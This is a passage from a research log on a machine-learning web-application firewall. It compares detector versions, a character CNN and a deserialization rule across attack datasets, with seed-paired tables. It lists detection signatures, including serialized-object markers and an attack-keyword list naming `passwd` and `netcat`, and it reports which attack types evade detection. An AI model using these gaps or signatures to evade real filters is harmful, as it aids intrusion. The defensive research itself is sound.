98.54 (v3), 98.37 (`b1-both`) and 98.61 (v4).

Effects, paired by seed, in points: mean (lowest to highest) and the number of seeds with the
sign of the mean. **Bold** means clear: at least 4 of 5 seeds agree in sign and the mean is
larger than the seed spread of the base. For the method request, only the mean and the sign
count.

| Effect | Validation det. | Validation FA | Injected test FA | ModSec-WP det. | ECML FA | SR-BH X-WAD det. | SR-BH X-WAD FA | ATRDF det. | ATRDF FA | CSIC FA | ModSecurity logs det. |
|---|---|---|---|---|---|---|---|---|---|---|---|
| v4 − `b1-both`, distinct | +0.26 (−0.22 to +0.63) 4/5 | −0.18 (−1.91 to +1.74) 3/5 | +0.03 (−0.29 to +0.18) 3/5 | +0.78 (+0.11 to +1.72) 5/5 | +2.01 (−0.46 to +7.01) 3/5 | +1.30 (−4.09 to +8.34) 3/5 | +0.04 (−0.07 to +0.17) 3/5 | +3.24 (+0.69 to +5.13) 5/5 | **+0.25 (−0.16 to +1.35) 4/5** | **+0.04 (+0.02 to +0.06) 5/5** | +11.15 (−6.63 to +25.42) 4/5 |
| `b1-both` seed spread | 0.67 | 2.15 | 0.33 | 2.24 | 7.49 | 6.76 | 0.12 | 4.15 | 0.17 | 0.03 | 22.82 |
| v4 − v3, distinct | +0.34 (+0.00 to +1.03) 4/5 | +0.29 (−0.15 to +1.08) 3/5 | +0.09 (+0.00 to +0.18) 4/5 | +1.11 (−0.40 to +2.40) 4/5 | +1.76 (−0.78 to +4.28) 4/5 | **−28.50 (−31.52 to −21.46) 5/5** | **−3.55 (−3.70 to −3.38) 5/5** | **+3.77 (+1.28 to +4.86) 5/5** | **+0.28 (+0.00 to +1.36) 4/5** | **+0.04 (+0.03 to +0.04) 5/5** | +10.23 (+3.33 to +25.51) 5/5 |
| v3 seed spread | 0.85 | 1.16 | 0.11 | 2.47 | 5.04 | 2.81 | 0.21 | 3.44 | 0.01 | 0.02 | 14.00 |
| v4 − `b1-both`, request | +0.24 3/5 | +0.12 3/5 | +0.15 4/5 | +0.86 3/5 | +3.44 3/5 | +2.25 4/5 | +0.02 3/5 | +4.18 5/5 | +0.24 3/5 | **+0.32 4/5** | +11.86 4/5 |
| v4 − v3, request | +0.07 3/5 | −0.15 4/5 | +0.06 2/5 | +0.47 4/5 | −1.31 3/5 | **−29.29 5/5** | **−4.25 5/5** | +3.22 5/5 | +0.02 2/5 | **+0.30 4/5** | +5.92 4/5 |

The ranking (AUC, and the detection at 1% false alarms on the set), option C:

| Effect | ModSec-WP AUC | ECML det. at 1% | SR-BH X-WAD det. at 1% | ATRDF det. at 1% |
|---|---|---|---|---|
| v4 − `b1-both` | **−0.0058 5/5** | **−7.03 5/5** | +2.65 3/5 | **+1.79 5/5** |
| v4 − v3 | +0.0060 5/5 | −8.61 5/5 | **+25.41 5/5** | +0.82 4/5 |

Per attack type (option C, distinct), the clear effects and the large ones:

| Set and type | v4 − `b1-both` | v4 − v3 |
|---|---|---|
| ATRDF log4shell | **+31.45 5/5** (0.65% → 32.10%) | **+30.74 5/5** |
| ATRDF sqli | +5.35 5/5 | **+5.55 5/5** |
| ATRDF cmdi | −10.86 2/5 | −5.41 1/5 |
| ModSec-WP cmdi | +9.50 5/5 | +12.41 5/5 |
| ModSec-WP xss | **+1.35 5/5** | +0.74 4/5 |
| ECML path traversal | +2.38 5/5 | **+2.79 5/5** |
| ECML ldapi | −2.10 5/5 | **−2.36 5/5** |
| ECML xss | +0.13 4/5 | **−1.16 5/5** |
| SR-BH X-WAD cmdi | +2.84 3/5 | **−5.20 4/5** |
| SR-BH X-WAD sqli / crlf / X-WAD rows | +1.79 / +1.58 / +0.89 | **−28.62 / −70.02 / −39.49** |

The B4 check set (865 requests with the val part of the B4 values; `v4-check-set`), detection in
%, mean of the 5 seeds: cmdi 49.4 (`b1-both`) → 96.5 (v4), log4shell 17.9 → 98.1,
deserialization 2.2 → 2.8 (not in v4). The runs with one addition alone gave 97 and 99.

### What v4 shows

- **cmdi and log4shell work together.** The gains of the B4 runs with one addition stay: ATRDF
  log4shell 0.65% → 32.10% (clear; log4shell alone: 36.8%), check set cmdi 96.5% and log4shell
  98.1%. ModSec-WP cmdi +9.5 is not measurable (the `b1-both` spread is 15.9).
- **Against `b1-both`, the costs of B4 stay:** ECML detection at 1% false alarms on the set
  −7.0 (clear, as with cmdi alone), ModSec-WP AUC −0.0058 (clear), and small ATRDF (+0.25) and
  CSIC (+0.04) false-alarm rises. Validation does not change measurably.
- **Against v3, SR-BH is the large change, and it comes from B1:** SR-BH X-WAD detection −28.5
  and false alarms −3.55 (both clear). As step B1 showed, about half of the v3 detections there
  came from the cookie value `http://www.example.com`, a normal value that many attack requests
  carry too. At 1% false
  alarms on the set, v4 finds much more (+25.4, clear), so the ranking is better. Compare SR-BH
  only with runs that have the `http://` fix.
- **ATRDF cmdi depends on the seed:** each model finds either 74.1% or 46.9%. v3 had 74.1% with
  seed 2026 only; `b1-both` with 2 seeds; all 5 v4 seeds have 46.9%. So the drop of the single
  model (`baseline-v3` 74.1% → `baseline-v4` 46.9%) is not a measured effect.
- **The test results are not a fair estimate of the gain.** The B4 types were chosen from
  test-set errors. Validation (+0.34 against v3) does not change measurably.

### Final model `baseline-v4` (seed 2026)

Option C, detection / false alarms at the validation threshold, on the whole test sets. One model,
so read it with the seed table above.

| Test set | v3 C | v4 C | v4 C AUC (v3) | v4 C at 1% on the set (v3) | v4 B | v4 C OR rule (v3) |
|---|---|---|---|---|---|---|
| Injected test | 99.07% / 0.21% | 98.88% / 0.21% | 0.9992 (0.9992) | – | 99.08% / 0.42% | – |
| ModSec-WP | 91.89% / 0.43% | 92.96% / 0.27% | 0.9841 (0.9771) | 94.64% (92.59%) | 93.55% / 0.45% | 92.96% / 0.28% (91.89%) |
| ECML/PKDD 2007 | 92.95% / 11.84% | 92.63% / 13.24% | 0.9589 (0.9619) | 60.68% (76.76%) | 90.11% / 12.88% | 92.84% / 15.48% (93.12%) |
| SR-BH 2020, X-WAD labels | 73.51% / 3.88% | 42.94% / 0.32% | 0.8994 (0.8940) | 49.28% (30.92%) | 46.09% / 0.39% | 43.46% / 0.40% (74.03%) |
| SR-BH 2020, original labels | 75.27% / 19.30% | 48.49% / 6.50% | 0.8403 (0.8313) | 11.62% (12.10%) | 52.01% / 7.04% | 49.17% / 6.57% (75.95%) |
| ATRDF | 37.73% / 0.01% | 39.01% / 0.01% | 0.7850 (0.7906) | 40.98% (38.80%) | 36.32% / 0.11% | 39.01% / 0.01% (37.73%) |
| CSIC 2010 | 19.40% / 0.02% | 19.54% / 0.06% | 0.6064 (0.6098) | 20.22% (21.13%) | 19.86% / 0.08% | 24.49% / 0.06% (24.35%) |
| ModSecurity logs (attacks only, body logged) | 29.84% | 33.36% | – | – | 39.41% | 91.79% (91.45%) |

Validation (option C, threshold 1.295): detection 98.61%, false alarms 0.46% on untouched
requests and 0.47% on swap requests, AUC 0.9987. v3: threshold 2.173, 98.61%, 0.45%, 0.43%.

Per attack type (option C): ATRDF log4shell 1.7% → 32.3%, ATRDF sqli 52.8% → 57.3%, ATRDF cmdi
74.1% → 46.9% (the seed effect above), ModSec-WP cmdi 48.4% → 61.3%, SR-BH X-WAD cmdi 92.0% →
85.4%.

Thresholds (`threshold-methods-v2`, option C): with the method request, v4 gets the threshold
0.524 (0.92% false alarms, 99.01% detection); the most frequent false-alarm value is a query
value `g-xxxxxxxxxxxxxxx` (37 requests). The method distinct counts it once: threshold 1.295,
0.46% false alarms. The v4 scores are on a lower scale than the v3 scores (distinct threshold
1.295 against 2.173), so compare thresholds only within a model.

### Against open-appsec (sample)

The same 55,000 sampled requests and open-appsec events as for v2 and v3 (no new WAF run). The
table is in the [open-appsec comparison](openappsec-comparison.md#baseline-v3-and-v4-against-open-appsec).
On the sample, v4 option C finds: ModSec-WP 92.7% / 0.28% (open-appsec High+ 86.7% / 4.4%),
ECML 92.2% / 13.2% (20.2% / 0.3%), SR-BH X-WAD 44.3% / 0.13% (63.2% / 1.1%), ATRDF 32.0% / 0%
(63.9% / 12.7%), CSIC 19.6% / 0.10% (20.8% / 2.6%), ModSecurity logs 32.8%, or 92.8% with the
rule (87.4%).

## Step B3 on v4: long values in parts

On 6 December 2026. Step B3 had no effect on `b1-both`, because the model did not know the ATRDF
log4shell expression. v4 knows it (step B4), so `scripts/scoring_runs.py` scored the 5 seed models
of `seeds-v4` again with both B3 variants (`b3-long-parts-window-v4`, `b3-long-parts-split-v4`;
17 minutes, no training). The comparison is paired with `seeds-v4` (`b3-vs-v4`,
`b3-vs-v4-request`). The scoring check against the seed run passed.

The mean of the 5 seeds, option C, detection / false alarms in %:

| Set | v4 distinct | window distinct | split distinct | v4 request | split request |
|---|---|---|---|---|---|
| Validation | 98.70 / 1.05 | 97.72 / 0.67 | 97.80 / 0.37 | 98.61 / 0.62 | 98.64 / 0.76 |
| Injected test | 98.99 / 0.33 | 98.03 / 0.21 | 98.08 / 0.37 | 98.92 / 0.43 | 98.92 / 0.64 |
| ModSec-WP | 92.69 / 0.47 | 85.13 / 0.21 | 85.25 / 0.26 | 92.58 / 0.40 | 92.64 / 0.48 |
| ECML | 92.84 / 12.87 | 86.24 / 6.26 | 86.78 / 6.39 | 92.04 / 13.97 | 91.83 / 11.21 |
| SR-BH X-WAD | 43.59 / 0.35 | 39.60 / 0.22 | 40.47 / 0.22 | 43.72 / 0.44 | 45.92 / 0.36 |
| ATRDF | 39.03 / 0.29 | 37.23 / 0.06 | 40.56 / 0.06 | 39.12 / 0.26 | 42.53 / 0.09 |
| CSIC | 19.56 / 0.05 | 17.09 / 0.02 | 17.35 / 0.02 | 19.64 / 0.33 | 19.13 / 0.04 |
| ModSecurity logs (detection) | 36.08 | 21.81 | 23.65 | 36.67 | 31.54 |

ATRDF log4shell (method distinct): 32.10% (v4), 26.43% (window), 58.29% (split).

Clear effects of split (paired by seed, against `seeds-v4`):

- **Method distinct (the v4 method):** ATRDF log4shell +26.19 (5/5), ATRDF detection +1.53, ATRDF
  detection at 1% false alarms on the set +4.43, ECML false alarms −6.48. But the threshold rises,
  because parts of long normal values score higher: validation detection −0.91 (5/5, spread
  0.18), injected-test detection −0.90, ModSec-WP −7.44, ECML −6.06, CSIC −2.21, ATRDF sqli −6.01,
  and the ModSecurity logs with the path rule −3.82.
- **Method request (the same false-alarm rate on validation):** only the ATRDF ranking gain is
  clear (+4.43 at 1% on the set). ATRDF detection +3.42 (5/5) is inside the seed spread (3.78);
  validation +0.03 and all other sets are not measurable.
- **Window:** worse than split everywhere, also on ATRDF log4shell (−5.67, clear).

**Verdict: not kept.** With the v4 threshold method, split costs validation detection clearly
(−0.91), the only fair set, and costs detection on four test sets. With the request method, the
only clear gain is the ranking of one test set. The log4shell gain is real (the expression in a
long URL is found when the URL is cut at `${`, `;` and `&`), but scoring every long value in parts
raises the normal scores everywhere. A narrower form, for example parts only for values that hold
`${`, would need its own test on validation.

### Split only for values with `${` (`b3-split-jndi-v4`)

The B3 split parts, but only for a value whose normalized form (percent and HTML decoding) holds
`${`; all other values are scored as in v4 (`scoring_runs.py` variant `parts-split-jndi`, 8
minutes; paired with `seeds-v4` in `b3-jndi-vs-v4` and `b3-jndi-vs-v4-request`). In validation,
1,777 values get such parts. The scoring check against the seed run passed.

| Set (option C) | v4 distinct | split-jndi distinct | v4 request | split-jndi request |
|---|---|---|---|---|
| Validation | 98.70 / 1.05 | 98.51 / 1.02 | 98.61 / 0.62 | 98.61 / 0.65 |
| Injected test | 98.99 / 0.33 | 98.87 / 0.42 | 98.92 / 0.43 | 98.92 / 0.58 |
| ModSec-WP | 92.69 / 0.47 | 92.23 / 0.44 | 92.58 / 0.40 | 92.58 / 0.40 |
| ECML | 92.84 / 12.87 | 92.02 / 11.17 | 92.04 / 13.97 | 92.04 / 13.97 |
| SR-BH X-WAD | 43.59 / 0.35 | 42.03 / 0.32 | 43.72 / 0.44 | 43.79 / 0.44 |
| ATRDF | 39.03 / 0.29 | 42.54 / 0.13 | 39.12 / 0.26 | 43.23 / 0.26 |
| CSIC | 19.56 / 0.05 | 19.41 / 0.04 | 19.64 / 0.33 | 19.64 / 0.33 |
| ModSecurity logs (detection) | 36.08 | 32.61 | 36.67 | 36.68 |

- **ATRDF log4shell** (distinct): 32.10% → 69.06% (+36.96, 5/5, clear). ATRDF detection +3.51
  (distinct) and +4.11 (request), both clear; ATRDF detection at 1% on the set +4.44 (clear).
- **Method distinct:** validation detection −0.19 (5/5; the v4 spread is 0.18, so clear), ECML
  detection −0.81 and false alarms −1.70 (clear). The reason: normal values with `${` (templates)
  get parts that score higher, and these new distinct values raise the distinct threshold (seed
  2026: 1.295 → 1.570).
- **Method request:** the thresholds do not change. Validation detection is the same (+0.00),
  validation false alarms +0.03 (not measurable), injected-test false alarms +0.16 (not
  measurable); all other sets are the same, except ATRDF.

**Verdict: not kept, by a small margin.** With the v4 threshold method, validation detection falls
clearly, although only just above the seed spread (−0.19 against 0.18). With the method request it
would be a clear ATRDF gain with no measurable cost on validation. A "v4.1" with it would be v4
with `parts-split-jndi` scoring (no new training set); it needs a decision on the threshold method
first. **Decision:** no v4.1 (see [threshold method and v4.1](#threshold-method-and-v41)).

## Deserialization rule

On 6 December 2026. Step B4 showed that the value model learns class names (`builtins.eval`), not
the format of serialized objects. `scripts/deser_rules.py` is a rule beside the model, like the
sensitive-path rule: a field value is an alarm when it holds a serialized object. It reads the
structure of the format and ignores the names:

| Format | Alarm when |
|---|---|
| Python pickle | Protocol 2–5 header, or protocol 0/1 text that starts with a GLOBAL or INST line. The opcodes (read with `pickletools.genops`, which runs nothing) have a global lookup (GLOBAL, STACK_GLOBAL, INST) and a call or build (REDUCE, INST, OBJ, NEWOBJ, NEWOBJ_EX, BUILD) |
| Java | Stream magic `aced0005` (base64 `rO0AB`), then TC_OBJECT and a class descriptor with a class name |
| PHP | `O:<n>:"<class>":<k>:{` with a class name of n bytes |
| .NET | BinaryFormatter header record (base64 `AAEAAAD/////`), or JSON `"$type"` with a type name that has a dot |
| Node | `_$$ND_FUNC$$_` |

The rule tries the value, percent and HTML decoding (two passes), the bytes behind percent codes,
the 3 longest base64 tokens (as the model) and hex tokens. Data with a header that cannot be read to
its end gives no alarm ("not parsed"). Plain data pickles (lists, dicts, numbers, text) give no
alarm. The rule has no threshold and no setting from a test set. The numbers come from
`data/processed/model/deser-rule-v1/manifest.json` (2 minutes), with `baseline-v4`, option C, at
its validation threshold.

**Validation:** no alarm on the 15,000 normal and 7,500 swap requests (one pickle header that was
not parsed). The rule also gives no alarm on the 1,737,788 training fields. So no allow-list was
needed, and none could be chosen on training or validation data.

**Injected test:** 190 of the 15,000 normal requests (1.27%) are alarms, all from one cookie
(`FeatureContext`) of one site (`browsing_2024_opodo_ni`): a real Java object (a class descriptor
after the stream magic). The same cookie gives 102 swap alarms. This is the cookie that step B4
also turned into false alarms. The rule is right that it is a serialized Java object; such a cookie
needs an allow-list for its site, which only that site's own normal traffic can give.

Detection / false alarms in %:

| Set | Rule alone | v4 | v4 OR rule | v4 OR rule OR path rule |
|---|---|---|---|---|
| Validation | 0 / 0 | 98.61 / 0.46 | 98.61 / 0.46 | 98.63 / 0.46 |
| Injected test | 1.35 / 1.27 | 98.88 / 0.21 | 98.88 / 1.48 | 98.88 / 1.48 |
| ModSec-WP | 0 / 0 | 92.96 / 0.27 | 92.96 / 0.27 | 92.96 / 0.28 |
| ECML/PKDD 2007 | 0 / 0 | 92.63 / 13.24 | 92.63 / 13.24 | 92.84 / 15.48 |
| SR-BH 2020, X-WAD labels | 0 / 0 | 42.94 / 0.32 | 42.94 / 0.32 | 43.46 / 0.40 |
| ATRDF | 20.68 / 0 | 39.01 / 0.01 | **59.69 / 0.01** | 59.69 / 0.01 |
| CSIC 2010 | 0 / 0 | 19.54 / 0.06 | 19.54 / 0.06 | 24.49 / 0.06 |
| ModSecurity logs (attacks only) | 0.03 | 33.36 | 33.38 | 91.80 |

- **ATRDF:** the rule finds 13,921 of the 13,954 cookie attacks of type "other" (99.76%), all
  pickles (protocol 4, base64) with a global lookup and a call. v4 alone finds 0.09% of them, v4 OR
  rule 99.84%. 8 attack pickles were not parsed. No ATRDF normal request is an alarm (61 have a
  pickle header that was not parsed).
- **ModSecurity logs:** 18 attack requests with PHP, Java and .NET objects in the body.
- **The other sets:** no alarm, so no change.
- The rule is static and safe: it never runs a deserializer and never makes an object. Its tests
  use only harmless standard objects (a date, an ordered dict), plain data, the inert B4 samples,
  random bytes and normal values.

**Verdict: report the rule beside the model**, like the path rule. On validation it costs nothing,
and on ATRDF it closes the largest gap (+20.68 points). Its known cost is a site that sends real
serialized objects in normal traffic (the injected-test cookie, 1.27% of the requests).

## Threshold method and v4.1

On 6 December 2026. Should v4 use the method request (1% of the normal validation requests) in
place of the method distinct, and should it score values with `${` in parts (split-jndi)? Three
settings on the same 5 v4 seed models (no new training): (a) v4 with the method distinct (the v4
setting), (b) v4 with the method request, (c) v4 with the method request and split-jndi scoring.
The effects are paired by seed: (b) minus (a) and (c) minus (a), with the clear rule and the seed
spread of (a) (`compare_ablations.py --run-method request`, output
`data/processed/model/v4-request-vs-distinct/manifest.json`; the means are in the table of
[split-jndi](#split-only-for-values-with--b3-split-jndi-v4)). The rule set before the run: v4.1 =
(c) if (c) is not worse than (a) on validation and on the injected test.

Effects in points, option C (mean, seeds with the sign of the mean):

| Set | (b) − (a) detection | (b) − (a) false alarms | (c) − (a) detection | (c) − (a) false alarms |
|---|---|---|---|---|
| Validation | −0.09 (2/5) | −0.43 (2/5) | −0.09 (2/5) | −0.39 (2/5) |
| Injected test | −0.07 (2/5) | +0.10 (2/5) | −0.07 (2/5) | **+0.25 (4/5, clear)** |
| ModSec-WP | −0.12 (2/5) | −0.08 (2/5) | −0.12 (2/5) | −0.08 (2/5) |
| ECML/PKDD 2007 | −0.79 (2/5) | +1.10 (3/5) | −0.79 (2/5) | +1.10 (3/5) |
| SR-BH 2020, X-WAD labels | +0.12 (3/5) | +0.09 (2/5) | +0.20 (3/5) | +0.09 (2/5) |
| ATRDF | +0.08 (3/5) | −0.02 (2/5) | **+4.19 (5/5, clear)** | −0.02 (2/5) |
| CSIC 2010 | +0.07 (3/5) | +0.28 (2/5) | +0.07 (3/5) | +0.28 (2/5) |
| ModSecurity logs | +0.59 (3/5) | – | +0.60 (3/5) | – |
| ModSecurity logs, model OR path rule | −0.72 (2/5) | – | −0.71 (2/5) | – |

All effects without "clear" are not measurable. The seed spread of (a) on the injected-test false
alarms is 0.18 points; (c) adds 0.25 (−0.12 to +0.85 over the seeds).

- **The method alone (b)** changes nothing measurably, on no set. But its threshold moves much more
  between seeds: 0.524 to 2.419 (range 1.895), against 1.274 to 1.560 (range 0.286) for the method
  distinct. So the false alarms of one seed can be far from the mean: on ECML, (b) minus (a) goes
  from −5.72 to +10.26 points.
- **Split-jndi with the method request (c)** keeps the ATRDF gain (+4.19, clear), but it adds
  false alarms on the injected test (+0.25, clear): normal values with `${` get parts that score
  above the threshold.
- **Deserialization rule** (seed 2026 only; `deser-rule-v1-request` against `deser-rule-v1`, with
  `deser_rules.py --method request`). The rule alarms do not depend on the threshold, so only the
  model part changes. Seed 2026 has the lowest request threshold (0.524 against 1.295), so here
  (b) moves much: validation 98.61 / 0.46 → 99.01 / 0.92; injected test, v4 OR rule, false alarms
  1.48 → 2.13; ATRDF, v4 OR rule, 59.69 / 0.01 → 61.74 / 1.07; ECML 92.63 / 13.24 → 95.58 /
  23.50. (c) with the rule was not computed (`deser_rules.py` does not score parts).
- **Path rule:** with the path rule, ModSecurity-log detection changes by −0.72 (b) and −0.71
  (c), not measurable.

**Verdict: v4 stays (method distinct, no split-jndi). There is no v4.1.** (c) is clearly worse
than (a) on the injected test (false alarms +0.25 points, 4 of 5 seeds). (b) gives no measurable
gain on any set, and its threshold is less stable between seeds. The ATRDF gain of split-jndi
is on a test set, and a test set does not choose a setting.

## ECML false alarms

On 6 December 2026. `baseline-v4` (seed 2026), option C, at its validation threshold (1.2955), marks
4,635 of the 35,006 normal ECML/PKDD 2007 requests (13.24%). `scripts/ecml_false_alarms.py`
describes these false alarms (22 seconds; output
`data/processed/model/ecml-false-alarms-v4/manifest.json`). It scores every field of each false
alarm again; the top field gives the score of the scores file (difference 0). **ECML is used here
only to understand the problem. It chooses no threshold and no setting.**

**The fields.** The top field (the field with the highest score) is in the query in 1,776 false
alarms (38.3%), a header in 1,283 (27.7%), a cookie in 869 (18.7%), the form body in 690 (14.9%),
the referer in 9 and the path in 8. Only three field names are frequent: `Pragma` 934 (20.2%),
`Cache-Control` 208 (4.5%) and `User-Agent` 135 (2.9%). The query and cookie names are random
words (for example `ulhhaeLRtlyiboe`); no other name is the top field of more than 19 false alarms.
In 4,296 false alarms (92.7%) only one field is above the threshold, in 325 two fields, in 14
three or more.

**The value forms.** In the form, a run of letters is `a`, a run of digits `9`, and a run of both
`x`. The most frequent form is `a='a'` (821, for example `Pragma: tooTC='rO'` or `Cache-Control: epf='n'`): a directive with a
value in single quotes. With the forms `a='x'`, `x='a'`, `9='a'` and `a='9'` (all in the top 20)
there are 1,128 such values. Then come one word (`a`, 304, for example `etct`), `a.a` (131, for
example `yboot.ini`), and short values with a backslash (`a\a` 87, `a\` 84, `\a` 58). The
`User-Agent` false alarms are old Mozilla strings (form `a/9.9 (x; a; a 9.9; a-a; a:9.9.9) a/9`,
68). Of the 4,635 top values, 1,545 have a single quote, 1,296 an equals sign, 976 a space, 763 a
backslash, 440 an angle bracket and 303 a parenthesis.

**Random or real-looking values.** A word list from real traffic: the words of 4 or more letters
that are in at least 2 distinct normal field values of validation (36,285 words). Of the top
values, 1,875 have a word that is not in the list ("random", for example `etct`), 324 have only
known words ("real-looking", for example the Mozilla strings), and 2,436 have no word of 4 or
more letters (for example `'ee` or `epf='n'`). So at most 324 (7.0%) are real-looking values; most
false alarms come from random synthetic values. 1,343 top values (29.0%) hold one of eight attack
words (`etc`, `boot.ini`, `passwd`, `echo`, `where`, `select`, `exec`, `netcat`; the list comes
from the top n-grams below), most often `boot.ini` (504). These words are common in normal ECML
traffic: 9,526 of the 35,006 normal requests (27.2%) have one in some field. This is an
approximation: a rare real word also counts as random.

**Path rule.** The path rule marks 908 normal ECML requests, all with the pattern `db-dump`: random
file names with the extension `.mdb` (for example `/yitoyaOocxuoajktbSo/.../pottw.mdb`). 123 of
them are also model false alarms; 785 are not. These 785 (2.24 points) make the 15.48% of
"v4 OR path rule".

**The n-grams.** The score of the linear model is the sum of coefficient × feature value. For the
top value of each false alarm, the parts are on average: n-grams +6.39, location column +0.74,
decoding-pass columns −0.88, length +0.50 and intercept −3.99 (mean score 2.77; the parts add up
to the score). The n-grams with the largest sum over the false alarms:

| n-gram | Coefficient | False alarms with it | Sum over the false alarms |
|---|---|---|---|
| `'` | 13.58 | 1,545 | 7,300 |
| `\` | 19.01 | 763 | 3,637 |
| `)` | 15.34 | 672 | 2,057 |
| space | 6.15 | 1,415 | 2,029 |
| `<` | 14.06 | 440 | 1,435 |
| `=` | 5.53 | 1,296 | 1,368 |
| `%` | 11.80 | 341 | 931 |
| `etc` | 13.62 | 238 | 628 |
| `;` | 7.37 | 354 | 518 |
| `t.ini` | 8.98 | 504 | 501 |

Single characters have the largest sums. A short value has few n-grams, so after the L2 norm
each n-gram has a large value, and one `'` (in `h='w'`) or `\` (in `e\el`) gives a large part of
the score. In the `Pragma` and `Cache-Control` false alarms, `'` gives 4,929 and 1,086 of the sum
and `=` 1,004 and 221. In the `User-Agent` false alarms, the space, `;` and `)` give the most.

**Possible fixes** (each one must be tested on validation, with the seed runs; ECML only shows the
size of the problem):

1. **Short values:** a lower weight for 1-grams, or n-grams of 2–5 characters only, or a higher
   `min_chars`. Risk: short attacks (`'`, `<script`) lose score.
2. **Header directives:** normal training values for `Pragma` and `Cache-Control` extension
   directives (`name=value`, also with quotes), like the B1 header values.
3. **Old browser strings:** normal `User-Agent` values of old browsers (Mozilla/1–6 with `X11`,
   `rv:`), like the B1 header values.
4. **Attack words inside words:** normal values with words that hold attack words (`etcetera`,
   `fetch`, `whereabouts`), so that `etc` or `where` alone is not enough. A non-linear model (the
   character CNN) may see the context better.
5. **Path rule:** `.mdb` as `db-dump` only when the file name is a known dump name; test on
   validation and on the injected test.


## Character CNN (cnn-v1)

A byte-level character CNN (`scripts/cnn_*.py`, PyTorch on the GPU) with the same training rows,
weights, normalization, threshold method (distinct) and scoring as v4. Seeds 2026–2028, paired
with the same seeds of `seeds-v4` (`cnn-v1-vs-v4`). Detection / false alarms in %, option C:

| Set | v4 | CNN |
|---|---|---|
| Validation | 98.69 / 1.05 | 99.45 / 0.33 |
| Injected test | 98.98 / 0.32 | 99.37 / 0.47 |
| ModSec-WP | 92.82 / 0.51 | 95.43 / 19.27 |
| ECML | 92.77 / 12.87 | 92.71 / 14.99 |
| SR-BH X-WAD | 44.93 / 0.37 | 59.22 / 1.78 |
| ATRDF | 38.92 / 0.46 | 56.41 / 1.87 |
| CSIC | 19.51 / 0.05 | 18.94 / 0.45 |

**Verdict: mixed, the CNN does not replace v4.** It is better on validation and finds clearly
more on ATRDF (sqli 57 → 97, cmdi 47 → 92, log4shell 32 → 67) and SR-BH X-WAD, but each seed
marks one frequent normal value that it did not see in training as an attack (old Firefox and
WordPress User-Agents, accented CSIC names), so the false alarms on the test sets rise and change
much between seeds. Next: more varied normal training values, v4 combined with the CNN, and
5 seeds with a fixed number of epochs. Details: [character CNN](cnn-model.md).

## v4 + CNN

No training: `scripts/combine_scores.py` scores the same fields with the v4 and CNN seed models
(seeds 2026–2028) and combines them (`v4-cnn-combo`). Detection / false alarms in %, option C,
method distinct, mean of the 3 seeds:

| Set | v4 | (a) mean prob. | (b) mean logit | (c) AND | (d) mean request |
|---|---|---|---|---|---|
| Validation | 98.69 / 1.05 | 99.52 / 0.46 | 99.53 / 0.36 | 98.59 / 0.11 | 99.59 / 0.64 |
| Injected test | 98.98 / 0.32 | 99.64 / 0.42 | 99.57 / 0.47 | 98.74 / 0.07 | 99.68 / 0.60 |
| ModSec-WP | 92.82 / 0.51 | 95.86 / 3.58 | 95.84 / 3.53 | 92.12 / 0.19 | 96.46 / 7.44 |
| ECML | 92.77 / 12.87 | 97.02 / 23.17 | 96.11 / 17.66 | 88.11 / 6.06 | 98.21 / 32.56 |
| SR-BH X-WAD | 44.93 / 0.37 | 57.88 / 1.67 | 58.47 / 1.61 | 43.98 / 0.34 | 66.86 / 3.20 |
| ATRDF | 38.92 / 0.46 | 51.03 / 0.96 | 52.78 / 0.94 | 38.89 / 0.00 | 55.07 / 3.27 |
| CSIC | 19.51 / 0.05 | 46.04 / 33.44 | 45.87 / 33.58 | 17.20 / 0.01 | 47.34 / 33.82 |

(a) and (b): the field score is the mean of the two probabilities or logits; (c): an alarm only
when both models are above their own threshold; (d): the mean of the two request probabilities.
**Verdict:** by the rule set before the run (not clearly worse than v4 on validation and the
injected test, then the best validation detection), (b) mean logit is chosen; (c) and (d) are
clearly worse on the injected test. But validation cannot see the false alarms on other sites:
with seed 2027, (a), (b) and (d) alarm on every CSIC request (the CSIC User-Agent is just below
the CNN threshold), and ECML false alarms rise clearly. v4 stays the main model. (c) AND has fewer
false alarms than v4 on every test set, but finds less. Details: [v4 + CNN](cnn-model.md#v4--cnn).

## Step B5: more varied normal values

On 6 December 2026. The error analysis of v4 ([ECML false alarms](#ecml-false-alarms)) and of the
character CNN ([CNN model](cnn-model.md)) showed that both models give false alarms on normal
values that they never saw in training: old and rare User-Agents (Firefox/31, Konqueror/3.5,
`WordPress/6.6.1; http://<ip>`), `Pragma` and `Cache-Control` values, short values with `'` or `\`,
and text with accented letters (CSIC). Step B5 adds such normal values to the training data
(details and commands: [model plan](model-plan.md#fix-runs-with-normal-data-step-b5)).

**Caveat.** The four kinds of values were chosen from the error analysis of test-set false alarms
(ECML, CSIC, ModSec-WP, ATRDF). So the gains on the test sets are optimistic. The values
themselves come from public knowledge of the formats (`scripts/normal_values.py` reads no file),
and the overlap removal makes sure that no test value is copied: a value is removed when a field
of a test set has the same text or the same skeleton.

### The new values

`data/processed/common/b5-normal-values-v1/manifest.json`; reserved hosts and documentation
addresses only; no scanner or attack-tool agent.

| Kind | Made | Removed: same text as a test field | Removed: same skeleton | Removed: attack value | Kept | Train split (training rows) |
|---|---|---|---|---|---|---|
| `ua` User-Agents | 24,000 | 74 | 3,331 | 0 | 20,595 | 16,257 (16,256) |
| `headers` Pragma, Cache-Control and other headers | 12,000 | 35 | 43 | 0 | 11,922 | 9,542 (9,531) |
| `text` accented text, raw and percent-encoded | 24,000 | 17 | 18 | 0 | 23,965 | 19,088 (19,088) |
| `quote` apostrophe or backslash | 10,000 | 1 | 0 | 1 | 9,998 | 7,987 (7,987) |

Most removed User-Agents have the skeleton (digits as 0) of a User-Agent in the ModSecurity logs,
SR-BH or ATRDF: common browser strings differ there only in their version numbers. One `quote`
value (`5'4`) has the skeleton of an attack value. 12 values were already training fields.

`training-set-v5` = `training-set-v4` + 52,862 normal rows (origins `b5-ua`, `b5-headers`,
`b5-text`, `b5-quote`; 1,601,684 normal and 188,966 attack rows). Checks: without the B5 rows,
the training rows are exactly the rows of `training-set-v4` in the same order (1,737,788 rows),
and the validation and injected-test requests are the same. The val split of the B5 values is a
check set of 6,716 normal validation-site requests, each with one B5 value (reporting only). Time:
values 2.5 minutes, build 9.5 minutes (4.8 GB), feature cache 3.3 minutes (3.98 GB on disk), 5
seeds with scoring 14.4 minutes.

### Linear model: v5 against v4 (5 seeds, option C)

`seeds-v5` (preset `v5`: the v4 setting on `training-set-v5`) against `seeds-v4`, paired by seed
(`v5-vs-v4`, and `v5-vs-v4-request` for the method request). Each cell: the mean of the 5 seeds
(lowest–highest), in %. **Bold**: clear effect.

